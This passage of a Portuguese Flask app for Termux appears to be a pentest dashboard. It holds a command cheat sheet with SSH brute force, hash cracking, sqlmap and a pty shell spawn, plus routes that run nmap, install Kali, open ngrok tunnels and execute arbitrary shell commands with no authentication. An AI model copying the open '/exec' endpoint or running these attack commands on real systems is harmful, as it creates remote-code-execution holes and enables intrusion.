            {cmd:'traceroute google.com',desc:'Rota dos pacotes'},
            {cmd:'dig google.com ANY',desc:'Consulta DNS completa'},
            {cmd:'nslookup google.com',desc:'Resolver DNS'},
            {cmd:'whois dominio.com',desc:'Informações do domínio'},
            {cmd:'curl -I https://site.com',desc:'Headers HTTP do site'},
            {cmd:'wget -O - url',desc:'Baixar conteúdo de URL'},
            {cmd:'nc -zv host 80',desc:'Checar porta com netcat'},
        ],
        'Git':[
            {cmd:'git init',desc:'Inicializar repositório'},
            {cmd:'git clone url',desc:'Clonar repositório'},
            {cmd:'git status',desc:'Status dos arquivos'},
            {cmd:'git add . && git commit -m "msg"',desc:'Add e commit tudo'},
            {cmd:'git push origin main',desc:'Enviar para remoto'},
            {cmd:'git pull',desc:'Atualizar repositório local'},
            {cmd:'git log --oneline',desc:'Histórico resumido'},
            {cmd:'git branch -a',desc:'Listar branches'},
            {cmd:'git checkout -b nova-branch',desc:'Criar e mudar de branch'},
            {cmd:'git stash',desc:'Salvar mudanças temporariamente'},
        ],
        'Python':[
            {cmd:'python3 -m http.server 8080',desc:'Servidor HTTP simples'},
            {cmd:'python3 -c "import pty;pty.spawn(\'/bin/bash\')"',desc:'Spawn shell TTY'},
            {cmd:'python3 -m venv venv && source venv/bin/activate',desc:'Ambiente virtual'},
            {cmd:'pip freeze > requirements.txt',desc:'Exportar dependências'},
            {cmd:'pip install -r requirements.txt',desc:'Instalar dependências'},
            {cmd:'python3 -c "print(__import__(\'os\').getcwd())"',desc:'Diretório atual via Python'},
        ],
        'Pentest':[
            {cmd:'curl -s https://ipinfo.io/json',desc:'Info do seu IP público'},
            {cmd:'curl -X POST url -d "param=val"',desc:'POST request'},
            {cmd:'nikto -h http://target',desc:'Scanner de vulnerabilidades web'},
            {cmd:'sqlmap -u "http://site/?id=1"',desc:'Teste de SQL Injection'},
            {cmd:'hydra -l user -P wordlist.txt ssh://target',desc:'Brute force SSH'},
            {cmd:'hashcat -m 0 hash.txt wordlist.txt',desc:'Quebrar hash MD5'},
            {cmd:'john --wordlist=rockyou.txt hash.txt',desc:'John The Ripper'},
            {cmd:'msfconsole',desc:'Iniciar Metasploit'},
            {cmd:'searchsploit termo',desc:'Buscar exploits locais'},
            {cmd:'base64 -d <<< "hash"',desc:'Decodificar base64'},
            {cmd:'echo -n "texto" | md5sum',desc:'Gerar MD5 no terminal'},
            {cmd:'openssl s_client -connect site:443',desc:'Checar certificado SSL'},
        ],
        'Processos':[
            {cmd:'ps aux',desc:'Listar todos os processos'},
            {cmd:'ps aux | grep python',desc:'Filtrar processos'},
            {cmd:'kill -9 PID',desc:'Matar processo forçado'},
            {cmd:'pkill nome',desc:'Matar por nome'},
            {cmd:'top / htop',desc:'Monitor interativo de processos'},
            {cmd:'nice -n 10 comando',desc:'Executar com prioridade'},
            {cmd:'nohup comando &',desc:'Rodar em background (persiste)'},
            {cmd:'jobs / fg / bg',desc:'Gerenciar jobs do shell'},
            {cmd:'screen -S sessao',desc:'Criar sessão screen'},
            {cmd:'tmux new -s sessao',desc:'Criar sessão tmux'},
        ],
    };
    let activecat='Todos';
    function buildCats(){const cats=document.getElementById('cats');const all=Object.keys(DATA);cats.innerHTML='<button class="cat active" onclick="setcat(\'Todos\',this)">Todos</button>'+all.map(c=>`<button class="cat" onclick="setcat('${c}',this)">${c}</button>`).join('');}
    function setcat(c,el){activecat=c;document.querySelectorAll('.cat').forEach(b=>b.classList.remove('active'));el.classList.add('active');renderAll();}
    function renderAll(){
        const q=document.getElementById('searchInput').value.toLowerCase();
        const cats=activecat==='Todos'?Object.keys(DATA):[activecat];
        let html='';let total=0;
        cats.forEach(cat=>{
            const items=DATA[cat].filter(i=>!q||(i.cmd+i.desc).toLowerCase().includes(q));
            if(!items.length)return;
            total+=items.length;
            html+=`<div class="section"><div class="section-title">${cat}</div>`;
            items.forEach(i=>{html+=`<div class="cmd-item" onclick="navigator.clipboard.writeText('${i.cmd.replace(/'/g,"\\'")}')"><div><div class="cmd-code">${i.cmd}</div><div class="cmd-desc">${i.desc}</div></div><button class="copy-mini" onclick="event.stopPropagation();navigator.clipboard.writeText('${i.cmd.replace(/'/g,"\\'")}')">📋</button></div>`;});
            html+='</div>';
        });
        document.getElementById('content').innerHTML=html||(q?`<div class="no-results">Nenhum resultado para "${q}"</div>`:'');
    }
    buildCats();
    renderAll();
</script>
</body>
</html>
"""

# ------------------------------------------------------------
# ROTAS
# ------------------------------------------------------------
@app.route('/')
def dashboard():
    return render_template_string(DASHBOARD_HTML)

@app.route('/exec', methods=['GET', 'POST'])
def executor_page():
    if request.method == 'GET':
        return render_template_string(EXEC_HTML)
    else:
        comando = request.json.get('comando', '').strip()
        if not comando:
            return jsonify(erro='Comando vazio')
        try:
            resultado = subprocess.check_output(comando, shell=True, text=True, stderr=subprocess.STDOUT)
            return jsonify(saida=resultado)
        except subprocess.CalledProcessError as e:
            return jsonify(erro=e.output)

@app.route('/notepad')
def notepad():
    return render_template_string(NOTEPAD_HTML)

@app.route('/calculator')
def calculator():
    return render_template_string(CALC_HTML)

@app.route('/password')
def password():
    return render_template_string(PASSWORD_HTML)

@app.route('/linux-manager')
def linux_manager():
    return render_template_string(LINUX_MANAGER_HTML)

@app.route('/linux/check-proot')
def check_proot():
    try:
        result = subprocess.run(['which', 'proot-distro'], capture_output=True, text=True)
        installed = result.returncode == 0
        if not installed:
            result2 = subprocess.run(['pkg', 'list-installed'], capture_output=True, text=True)
            installed = 'proot-distro' in result2.stdout
        return jsonify({'installed': installed})
    except:
        return jsonify({'installed': False})

@app.route('/linux/install-proot', methods=['POST'])
def install_proot():
    def generate():
        yield "Instalando proot-distro...\n"
        process = subprocess.Popen(['pkg', 'install', '-y', 'proot-distro'],
                                   stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1)
        for line in process.stdout:
            yield line
        process.wait()
        yield "\n✅ Concluído.\n" if process.returncode == 0 else "\n❌ Falha.\n"
    return app.response_class(generate(), mimetype='text/plain')

@app.route('/linux/list-distros')
def list_distros():
    try:
        result = subprocess.run(['proot-distro', 'list'], capture_output=True, text=True)
        lines = result.stdout.splitlines()
        distros = []
        for line in lines:
            line = line.strip()
            if not line or line.startswith('#'):
                continue
            parts = line.split(maxsplit=1)
            if len(parts) >= 1:
                alias = parts[0]
                name = parts[1] if len(parts) > 1 else alias
                if '(installed)' in name:
                    name = name.replace('(installed)', '').strip()
                distros.append({'alias': alias, 'name': name})
        return jsonify(distros)
    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/linux/installed')
def installed_distros():
    try:
        result = subprocess.run(['proot-distro', 'list'], capture_output=True, text=True)
        installed = []
        for line in result.stdout.splitlines():
            if '(installed)' in line:
                parts = line.split(maxsplit=1)
                if parts:
                    installed.append(parts[0])
        return jsonify({'installed': installed})
    except:
        return jsonify({'installed': []})

@app.route('/linux/install', methods=['POST'])
def install_distro():
    data = request.get_json()
    distro = data.get('distro')
    def generate():
        yield f"Instalando {distro}...\n"
        process = subprocess.Popen(['proot-distro', 'install', distro],
                                   stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1)
        for line in process.stdout:
            yield line
        process.wait()
        yield f"\n✅ {distro} instalado.\n" if process.returncode == 0 else f"\n❌ Falha.\n"
    return app.response_class(generate(), mimetype='text/plain')

@app.route('/linux/login', methods=['POST'])
def login_distro():
    data = request.get_json()
    distro = data.get('distro')
    def generate():
        yield f"Iniciando {distro}... (use 'exit')\n"
        process = subprocess.Popen(['proot-distro', 'login', distro],
                                   stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1)
        for line in process.stdout:
            yield line
        process.wait()
        yield f"\nSessão finalizada.\n"
    return app.response_class(generate(), mimetype='text/plain')

@app.route('/linux/remove', methods=['POST'])
def remove_distro():
    data = request.get_json()
    distro = data.get('distro')
    def generate():
        yield f"Removendo {distro}...\n"
        process = subprocess.Popen(['proot-distro', 'remove', distro],
                                   stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1)
        for line in process.stdout:
            yield line
        process.wait()
        yield f"\n✅ {distro} removido.\n" if process.returncode == 0 else f"\n❌ Falha.\n"
    return app.response_class(generate(), mimetype='text/plain')

@app.route('/kali-linux')
def kali_linux():
    return render_template_string(KALI_MANAGER_HTML)

@app.route('/kali/status')
def kali_status():
    kali_dir = os.path.expanduser("~/kali-arm64")
    installed = os.path.isdir(kali_dir)
    return jsonify({'installed': installed})

@app.route('/kali/install', methods=['POST'])
def install_kali():
    def generate():
        yield "Preparando instalação do Kali NetHunter Rootless...\n"
        subprocess.run(['pkg', 'install', '-y', 'wget'], capture_output=True)
        yield "Baixando script oficial...\n"
        subprocess.run(['wget', '-O', 'install-nethunter-termux', 'https://offs.ec/2MceZWr'], capture_output=True)
        os.chmod('install-nethunter-termux', 0o755)
        yield "Executando instalador (com respostas automáticas)...\n"
        answers = "y\n1\ny\n1\n"
        cmd = f'printf "{answers}" | bash ./install-nethunter-termux'
        process = subprocess.Popen(cmd, shell=True,
                                   stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1)
        for line in process.stdout:
            yield line
        process.wait()
        if process.returncode == 0:
            yield "\n✅ Kali Linux instalado!\n"
        else:
            yield "\n❌ Falha na instalação.\n"
        subprocess.run(['rm', '-f', 'install-nethunter-termux'])
    return app.response_class(generate(), mimetype='text/plain')

@app.route('/kali/login', methods=['POST'])
def login_kali():
    def generate():
        yield "Iniciando Kali Linux... (digite 'exit' para sair)\n"
        nethunter_script = os.path.expanduser("~/nethunter")
        kali_dir = os.path.expanduser("~/kali-arm64")
        if os.path.exists(nethunter_script):
            process = subprocess.Popen(['bash', nethunter_script], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1)
        elif os.path.isdir(kali_dir):
            process = subprocess.Popen(['proot', '-0', '-w', '/root', '-b', '/dev', '-b', '/proc', '-b', '/sys',
                                        '-b', kali_dir + ':/', '-b', '/sdcard', '/usr/bin/env', '-i',
                                        'HOME=/root', 'PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin',
                                        'TERM=xterm-256color', 'LANG=C.UTF-8', '/bin/bash'],
                                       stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1)
        else:
            yield "Erro: Kali não encontrado. Instale primeiro.\n"
            return
        for line in process.stdout:
            yield line
        process.wait()
        yield "\nSessão Kali finalizada.\n"
    return app.response_class(generate(), mimetype='text/plain')

@app.route('/kali/remove', methods=['POST'])
def remove_kali():
    def generate():
        kali_dir = os.path.expanduser("~/kali-arm64")
        if os.path.isdir(kali_dir):
            yield "Removendo Kali...\n"
            process = subprocess.Popen(['rm', '-rf', kali_dir], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
            for line in process.stdout:
                yield line
            process.wait()
            yield "✅ Kali removido.\n"
        else:
            yield "Kali não encontrado.\n"
    return app.response_class(generate(), mimetype='text/plain')

# Túneis
active_tunnels = {'ngrok': None, 'cloudflare': None}
@app.route('/tunnels')
def tunnels_page():
    return render_template_string(TUNNELS_HTML)

@app.route('/tunnels/ngrok/install', methods=['POST'])
def install_ngrok_endpoint():
    def generate():
        yield "Instalando ngrok...\n"
        if os.path.exists('n26'):
            yield "Usando ps.ngrok (n26)...\n"
            os.chmod('n26', 0o755)
            answers = "1\nn\n"
            process = subprocess.Popen(['bash', './n26'], stdin=subprocess.PIPE,
                                       stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1)
            process.stdin.write(answers)
            process.stdin.close()
            for line in process.stdout:
                yield line
            process.wait()
            if process.returncode == 0:
                yield "✅ ngrok instalado via ps.ngrok.\n"
            else:
                yield "❌ Falha via n26, fallback...\n"
                subprocess.run(['pkg', 'install', '-y', 'wget', 'unzip'], capture_output=True)
                subprocess.run(['wget', 'https://bin.equinox.io/c/bNyj1mQVY4c/ngrok-v3-stable-linux-arm64.zip', '-O', 'ngrok.zip'], capture_output=True)
                subprocess.run(['unzip', '-o', 'ngrok.zip'], capture_output=True)
                subprocess.run(['chmod', '+x', 'ngrok'], capture_output=True)
                subprocess.run(['mv', 'ngrok', '$PREFIX/bin/'], capture_output=True, shell=True)
                yield "✅ ngrok instalado via fallback.\n"
        else:
            subprocess.run(['pkg', 'install', '-y', 'wget', 'unzip'], capture_output=True)
            subprocess.run(['wget', 'https://bin.equinox.io/c/bNyj1mQVY4c/ngrok-v3-stable-linux-arm64.zip', '-O', 'ngrok.zip'], capture_output=True)
            subprocess.run(['unzip', '-o', 'ngrok.zip'], capture_output=True)
            subprocess.run(['chmod', '+x', 'ngrok'], capture_output=True)
            subprocess.run(['mv', 'ngrok', '$PREFIX/bin/'], capture_output=True, shell=True)
            yield "✅ ngrok instalado.\n"
    return app.response_class(generate(), mimetype='text/plain')

@app.route('/tunnels/ngrok/set-token', methods=['POST'])
def set_ngrok_token():
    data = request.get_json()
    token = data.get('token')
    if not token:
        return jsonify({'error': 'Token não fornecido'}), 400
    result = subprocess.run(['ngrok', 'config', 'add-authtoken', token], capture_output=True, text=True)
    return jsonify({'success': result.returncode == 0, 'error': result.stderr})

@app.route('/tunnels/ngrok/status')
def ngrok_status():
    installed = subprocess.run(['which', 'ngrok'], capture_output=True).returncode == 0
    running = active_tunnels['ngrok'] is not None and active_tunnels['ngrok'].poll() is None
    return jsonify({'installed': installed, 'running': running})

@app.route('/tunnels/ngrok/start', methods=['POST'])
def start_ngrok_tunnel():
    data = request.get_json()
    port = data.get('port', 5000)
    def generate():
        yield f"Iniciando ngrok na porta {port}...\n"
        cmd = ['ngrok', 'http', str(port), '--log=stdout']
        process = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1, preexec_fn=os.setsid)
        active_tunnels['ngrok'] = process
        for line in process.stdout:
            yield line
        process.wait()
        if active_tunnels['ngrok'] == process:
            active_tunnels['ngrok'] = None
    return app.response_class(generate(), mimetype='text/plain')

@app.route('/tunnels/ngrok/stop', methods=['POST'])
def stop_ngrok_tunnel():
    if active_tunnels['ngrok']:
        os.killpg(os.getpgid(active_tunnels['ngrok'].pid), signal.SIGTERM)
        active_tunnels['ngrok'] = None
    return jsonify({'status': 'stopped'})

@app.route('/tunnels/cloudflare/install', methods=['POST'])
def install_cloudflare_endpoint():
    def generate():
        yield "Instalando cloudflared...\n"
        if os.path.exists('n26'):
            yield "Usando ps.ngrok (n26) para cloudflared...\n"
            os.chmod('n26', 0o755)
            answers = "2\nn\n"
            process = subprocess.Popen(['bash', './n26'], stdin=subprocess.PIPE,
                                       stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1)
            process.stdin.write(answers)
            process.stdin.close()
            for line in process.stdout:
                yield line
            process.wait()
            if process.returncode == 0:
                yield "✅ cloudflared instalado via ps.ngrok.\n"
            else:
                yield "❌ Falha via n26, fallback...\n"
                subprocess.run(['pkg', 'install', '-y', 'wget'], capture_output=True)
                subprocess.run(['wget', 'https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-arm64', '-O', 'cloudflared'], capture_output=True)
                subprocess.run(['chmod', '+x', 'cloudflared'], capture_output=True)
                subprocess.run(['mv', 'cloudflared', '$PREFIX/bin/'], capture_output=True, shell=True)
                yield "✅ cloudflared instalado via fallback.\n"
        else:
            subprocess.run(['pkg', 'install', '-y', 'wget'], capture_output=True)
            subprocess.run(['wget', 'https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-arm64', '-O', 'cloudflared'], capture_output=True)
            subprocess.run(['chmod', '+x', 'cloudflared'], capture_output=True)
            subprocess.run(['mv', 'cloudflared', '$PREFIX/bin/'], capture_output=True, shell=True)
            yield "✅ cloudflared instalado.\n"
    return app.response_class(generate(), mimetype='text/plain')

@app.route('/tunnels/cloudflare/status')
def cloudflare_status():
    installed = subprocess.run(['which', 'cloudflared'], capture_output=True).returncode == 0
    running = active_tunnels['cloudflare'] is not None and active_tunnels['cloudflare'].poll() is None
    return jsonify({'installed': installed, 'running': running})

@app.route('/tunnels/cloudflare/start', methods=['POST'])
def start_cloudflare_tunnel():
    data = request.get_json()
    port = data.get('port', 5000)
    def generate():
        yield f"Iniciando Cloudflare na porta {port}...\n"
        cmd = ['cloudflared', 'tunnel', '--url', f'http://localhost:{port}', '--logfile', '-']
        process = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1, preexec_fn=os.setsid)
        active_tunnels['cloudflare'] = process
        for line in process.stdout:
            yield line
        process.wait()
        if active_tunnels['cloudflare'] == process:
            active_tunnels['cloudflare'] = None
    return app.response_class(generate(), mimetype='text/plain')

@app.route('/tunnels/cloudflare/stop', methods=['POST'])
def stop_cloudflare_tunnel():
    if active_tunnels['cloudflare']:
        os.killpg(os.getpgid(active_tunnels['cloudflare'].pid), signal.SIGTERM)
        active_tunnels['cloudflare'] = None
    return jsonify({'status': 'stopped'})

@app.route('/nmap')
def nmap_page():
    return render_template_string(NMAP_HTML)

@app.route('/nmap/scan', methods=['POST'])
def nmap_scan():
    data = request.get_json()
    target = data.get('target')
    if not target:
        return jsonify({'error': 'Alvo não informado'}), 400
    def generate():
        cmd = ['nmap']
        scan_type = data.get('scanType')
        if scan_type == 'custom':
            custom = data.get('customParams', '').strip()
            if custom:
                cmd.extend(shlex.split(custom))
        else:
            type_opts = {
                'ping': ['-sn'], 'comum': [], 'completo': ['-p-'],
                'versoes': ['-sV'], 'os': ['-O'], 'agressivo': ['-A'],
                'silencioso': ['-sS'], 'vuln': ['--script', 'vuln']
            }
            cmd.extend(type_opts.get(scan_type, []))
            if data.get('ports'):
                cmd.extend(['-p', data['ports']])
        if data.get('verbose'):
            cmd.append('-v')
        if data.get('reason'):
            cmd.append('--reason')
        if data.get('openOnly'):
            cmd.append('--open')
        if data.get('timing'):
            cmd.append(data['timing'])
        cmd.append(target)
        yield f"Comando: {' '.join(cmd)}\n\n"
        try:
            process = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1)
            for line in process.stdout:
                yield line
            process.wait()
            if process.returncode != 0:
                yield f"\nErro código {process.returncode}. Verifique se o nmap está instalado (pkg install nmap).\n"
        except FileNotFoundError:
            yield "❌ Nmap não encontrado. Instale com: pkg install nmap\n"
    return app.response_class(generate(), mimetype='text/plain')

@app.route('/sudo')
def sudo_page():
    return render_template_string(SUDO_HTML)

@app.route('/sudo/check')
def sudo_check():
    script = os.path.join(os.path.dirname(__file__), 'ps.sudo')
    if not os.path.exists(script):
        return jsonify({'installed': False, 'root_ok': False, 'message': 'Script ps.sudo não encontrado'})
    try:
        proc = subprocess.run([script, '--check'], capture_output=True, text=True, timeout=10)
        root_ok = proc.returncode == 0
        return jsonify({'installed': True, 'root_ok': root_ok, 'message': 'Root funcional!' if root_ok else 'Root negado'})
    except Exception as e:
        return jsonify({'installed': False, 'root_ok': False, 'message': str(e)})

@app.route('/sudo/info')
def sudo_info():
    script = os.path.join(os.path.dirname(__file__), 'ps.sudo')
    if not os.path.exists(script):
        return jsonify({'error': 'ps.sudo não encontrado'})
    try:
        proc = subprocess.run([script, '--info'], capture_output=True, text=True, timeout=10)
        if proc.returncode == 0:
            return jsonify({'info': proc.stdout})
        else:
            return jsonify({'error': proc.stderr})
    except Exception as e:
        return jsonify({'error': str(e)})

@app.route('/sudo/exec', methods=['POST'])
def sudo_exec():
    script = os.path.join(os.path.dirname(__file__), 'ps.sudo')
    if not os.path.exists(script):
        return jsonify({'error': 'ps.sudo não encontrado'}), 404
    data = request.get_json()
    command = data.get('command', '').strip()
    if not command:
        return jsonify({'error': 'Comando vazio'}), 400
    def generate():
        cmd = [script] + shlex.split(command)
        yield f"Executando via ps.sudo: {' '.join(cmd)}\n"
        try:
            process = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1)
            for line in process.stdout:
                yield line
            process.wait()
        except Exception as e:
            yield f"Erro: {str(e)}\n"
    return app.response_class(generate(), mimetype='text/plain')

@app.route('/ipinfo')
def ipinfo_page():
    return render_template_string(IPINFO_HTML)

@app.route('/api/ipinfo')
def ipinfo_api():
    ip = request.args.get('ip')
    if ip:
        url = f'http://ip-api.com/json/{ip}?fields=status,message,country,countryCode,region,regionName,city,zip,lat,lon,timezone,isp,org,as,query'
    else:
        url = 'http://ip-api.com/json/?fields=status,message,country,countryCode,region,regionName,city,zip,lat,lon,timezone,isp,org,as,query'
    try:
        r = requests.get(url, timeout=10)
        data = r.json()
        if data.get('status') == 'success':
            return jsonify(data)
        else:
            return jsonify({'error': data.get('message', 'Erro na consulta')}), 400
    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/pentest')
def pentest_page():
    return render_template_string(PENTEST_HTML)

@app.route('/thumbnails')
def thumbnails_page():
    return render_template_string(THUMBNAILS_HTML)

# ------------------------------------------------------------
# DNS / WHOIS
# ------------------------------------------------------------
@app.route('/dns')
def dns_whois_page():
    return render_template_string(DNS_WHOIS_HTML)

@app.route('/api/dns')
def api_dns():
    target = request.args.get('target', '').strip()
    if not target:
        return jsonify({'error': 'Alvo não informado'}), 400

    # Detecta se dig está disponível, senão usa nslookup
    use_dig = subprocess.call(['which', 'dig'], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL) == 0

    def query(rtype):
        try:
            if use_dig:
                out = subprocess.check_output(
                    ['dig', '+short', '+time=4', '+tries=1', target, rtype],
                    stderr=subprocess.DEVNULL, text=True, timeout=6
                )
                lines = [l.strip() for l in out.splitlines() if l.strip() and not l.startswith(';')]
            else:
                out = subprocess.check_output(
                    ['nslookup', '-type=' + rtype, target],
                    stderr=subprocess.DEVNULL, text=True, timeout=6
                )
                lines = []
                for l in out.splitlines():
                    l = l.strip()
                    if rtype == 'A' and l.startswith('Address:') and '#' not in l:
                        lines.append(l.replace('Address:', '').strip())
                    elif rtype != 'A' and rtype.lower() in l.lower():
                        parts = l.split('=')
                        if len(parts) > 1:
                            lines.append(parts[-1].strip())
            return lines
        except Exception:
            return []

    result = {}
    for rtype in ['A', 'AAAA', 'MX', 'NS', 'TXT', 'CNAME', 'SOA']:
        result[rtype] = query(rtype)

    # Fallback: se tudo vazio, tenta socket puro para A
    if not any(result.values()):
        try:
            ips = list({addr[4][0] for addr in socket.getaddrinfo(target, None)})
            result['A'] = ips
        except Exception:
            pass

    if not any(result.values()):
        return jsonify({'error': f'Sem registros DNS para "{target}". Verifique o domínio.'})

    return jsonify(result)

@app.route('/api/whois')
def api_whois():
    target = request.args.get('target', '').strip()
    if not target:
        return jsonify({'error': 'Alvo não informado'}), 400

    # Verifica se whois está instalado
    has_whois = subprocess.call(['which', 'whois'], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL) == 0
    if not has_whois:
        return jsonify({'error': 'Instale whois no Termux: pkg install whois'}), 500

    try:
        out = subprocess.check_output(
            ['whois', target], stderr=subprocess.DEVNULL, text=True, timeout=15
        )
    except subprocess.TimeoutExpired:
        return jsonify({'error': 'Timeout na consulta whois'}), 500
    except Exception as e:
        return jsonify({'error': str(e)}), 500

    # Parser linha a linha do output bruto
    fields = {
        'domain_name':     ['Domain Name','domain'],
        'registrar':       ['Registrar','registrar'],
        'creation_date':   ['Creation Date','created','Created On','Registration Time'],
        'expiration_date': ['Registry Expiry Date','Expiry Date','Registrar Registration Expiration Date','Expiration Time'],
        'updated_date':    ['Updated Date','last-modified','Last Modified'],
        'country':         ['Registrant Country','country'],
        'emails':          ['Registrar Abuse Contact Email','abuse-mailbox','tech-email'],
        'dnssec':          ['DNSSEC'],
        'name_servers':    ['Name Server','nserver'],
        'status':          ['Domain Status','status'],
    }

    result = {k: [] for k in fields}
    for line in out.splitlines():
        line = line.strip()
        if not line or line.startswith('%') or line.startswith('#'):
            continue
        if ':' not in line:
            continue
        key, _, val = line.partition(':')
        key = key.strip()
        val = val.strip()
        if not val:
            continue
        for field, aliases in fields.items():
            if any(key.lower() == a.lower() for a in aliases):
                if val not in result[field]:
                    result[field].append(val)

    # Converte listas de 1 item em string
    final = {}
    for k, v in result.items():
        if not v:
            final[k] = None
        elif len(v) == 1:
            final[k] = v[0]
        else:
            final[k] = v

    if not any(final.values()):
        return jsonify({'error': 'Nenhuma informação whois encontrada para este domínio.'})

    return jsonify(final)

@app.route('/api/rdns')
def api_rdns():
    target = request.args.get('target', '').strip()
    if not target:
        return jsonify({'error': 'Alvo não informado'}), 400
    try:
        resolved = list({addr[4][0] for addr in socket.getaddrinfo(target, None)})
        hostnames = []
        for ip in resolved[:4]:
            try:
                hostname = socket.gethostbyaddr(ip)[0]
                hostnames.append(f'{ip} → {hostname}')
            except Exception:
                hostnames.append(f'{ip} → (sem PTR)')
        return jsonify({'resolved_ips': resolved, 'hostnames': hostnames})
    except socket.gaierror:
        return jsonify({'error': f'Não foi possível resolver "{target}"'})
    except Exception as e:
        return jsonify({'error': str(e)})

# ------------------------------------------------------------
# HASH TOOLS
# ------------------------------------------------------------
@app.route('/hash')
def hash_page():
    return render_template_string(HASH_HTML)

@app.route('/api/hash', methods=['POST'])
def api_hash():
    data = request.get_json()
    text = data.get('text', '')
    algo = data.get('algo', 'ALL').upper()
    if not text:
        return jsonify({'error': 'Texto vazio'}), 400
    encoded = text.encode('utf-8')
    algos_map = {
        'MD5':    hashlib.md5(encoded).hexdigest(),
        'SHA1':   hashlib.sha1(encoded).hexdigest(),
        'SHA256': hashlib.sha256(encoded).hexdigest(),
        'SHA512': hashlib.sha512(encoded).hexdigest(),
    }
    if algo == 'ALL':
        return jsonify({'hashes': algos_map})
    elif algo in algos_map:
        return jsonify({'hashes': {algo: algos_map[algo]}})
    else:
        return jsonify({'error': f'Algoritmo "{algo}" não suportado'}), 400

# ------------------------------------------------------------
# ENCODE / DECODE
# ------------------------------------------------------------
@app.route('/encode')
def encode_page():
    return render_template_string(ENCODE_HTML)

# ------------------------------------------------------------
# MONITOR DO SISTEMA
# ------------------------------------------------------------
@app.route('/sysmon')
def sysmon_page():
    return render_template_string(SYSMON_HTML)

@app.route('/api/sysmon')
def api_sysmon():
    try:
        result = {}

        # ── CPU uso via /proc/stat (duas leituras) ──────────────
        def read_cpu_stat():
            with open('/proc/stat') as f:
                line = f.readline()
            vals = list(map(int, line.split()[1:]))
            idle = vals[3]
            total = sum(vals)
            return idle, total

        idle1, total1 = read_cpu_stat()
        time.sleep(0.4)
        idle2, total2 = read_cpu_stat()
        diff_idle  = idle2  - idle1
        diff_total = total2 - total1
        cpu_pct = round(100 * (1 - diff_idle / diff_total)) if diff_total else 0

        # núcleos
        cores = 0
        try:
            with open('/proc/cpuinfo') as f:
                cores = f.read().count('processor\t:')
        except Exception:
            pass

        # frequência
        freq = 'N/A'
        try:
            with open('/sys/devices/system/cpu/cpu0/cpufreq/scaling_cur_freq') as f:
                freq = f'{int(f.read().strip()) // 1000} MHz'
        except Exception:
            try:
                with open('/proc/cpuinfo') as f:
                    for line in f:
                        if 'cpu MHz' in line:
                            freq = f"{float(line.split(':')[1].strip()):.0f} MHz"
                            break
            except Exception:
                pass

        # uptime
        uptime = 'N/A'
        try:
            with open('/proc/uptime') as f:
                secs = int(float(f.read().split()[0]))
            d, rem = divmod(secs, 86400)
            h, rem = divmod(rem, 3600)
            m = rem // 60
            uptime = f'{d}d {h}h {m}m'
        except Exception:
            pass

        result['cpu'] = {
            'percent': cpu_pct,
            'cores': cores or 'N/A',
            'freq': freq,
            'uptime': uptime,
            'kernel': platform.release(),
            'arch': platform.machine(),
        }

        # ── Memória via /proc/meminfo ───────────────────────────
        def parse_meminfo():
            mem = {}
            try:
                with open('/proc/meminfo') as f:
                    for line in f:
                        parts = line.split()
                        if len(parts) >= 2:
                            mem[parts[0].rstrip(':')] = int(parts[1])
            except Exception:
                pass
            return mem

        mi = parse_meminfo()
        def kb(key): return mi.get(key, 0) * 1024

        mem_total = kb('MemTotal')
        mem_free  = kb('MemFree')
        mem_avail = kb('MemAvailable') or mem_free
        mem_used  = mem_total - mem_avail
        mem_pct   = round(100 * mem_used / mem_total) if mem_total else 0
        swap_total = kb('SwapTotal')
        swap_free  = kb('SwapFree')
        swap_used  = swap_total - swap_free

        result['mem'] = {
            'total':   _fmt_b(mem_total),
            'used':    _fmt_b(mem_used),
            'free':    _fmt_b(mem_avail),
            'percent': mem_pct,
            'swap':    f'{_fmt_b(swap_used)} / {_fmt_b(swap_total)}' if swap_total else 'N/A',
        }

        # ── Disco via df ────────────────────────────────────────
        disks = []
        try:
            out = subprocess.check_output(
                ['df', '-h', '--output=target,size,used,pcent'],
                stderr=subprocess.DEVNULL, text=True
            )
            for line in out.splitlines()[1:]:
                parts = line.split()
                if len(parts) == 4:
                    mount, total, used, pct_s = parts
                    # filtra mounts irrelevantes no Termux
                    if any(x in mount for x in ['/dev', '/sys', '/proc', '/apex', '/data/dalvik']):
                        continue
                    try:
                        pct_val = int(pct_s.replace('%',''))
                    except Exception:
                        pct_val = 0
                    disks.append({'mount': mount, 'total': total, 'used': used, 'pct': pct_val})
        except Exception:
            pass
        result['disks'] = disks[:5]

        # ── Rede via /proc/net/dev ──────────────────────────────
        net = []
        try:
            with open('/proc/net/dev') as f:
                lines = f.readlines()[2:]
            for line in lines:
                parts = line.split()
                if len(parts) < 10:
                    continue
                iface = parts[0].rstrip(':')
                if iface in ('lo',): continue
                rx = int(parts[1])
                tx = int(parts[9])
                if rx == 0 and tx == 0: continue
                net.append({'iface': iface, 'rx': _fmt_b(rx), 'tx': _fmt_b(tx)})
        except Exception:
            pass
        result['net'] = net[:4]

        # ── Processos via /proc ─────────────────────────────────
        procs = []
        try:
            mem_total_kb = mi.get('MemTotal', 1)
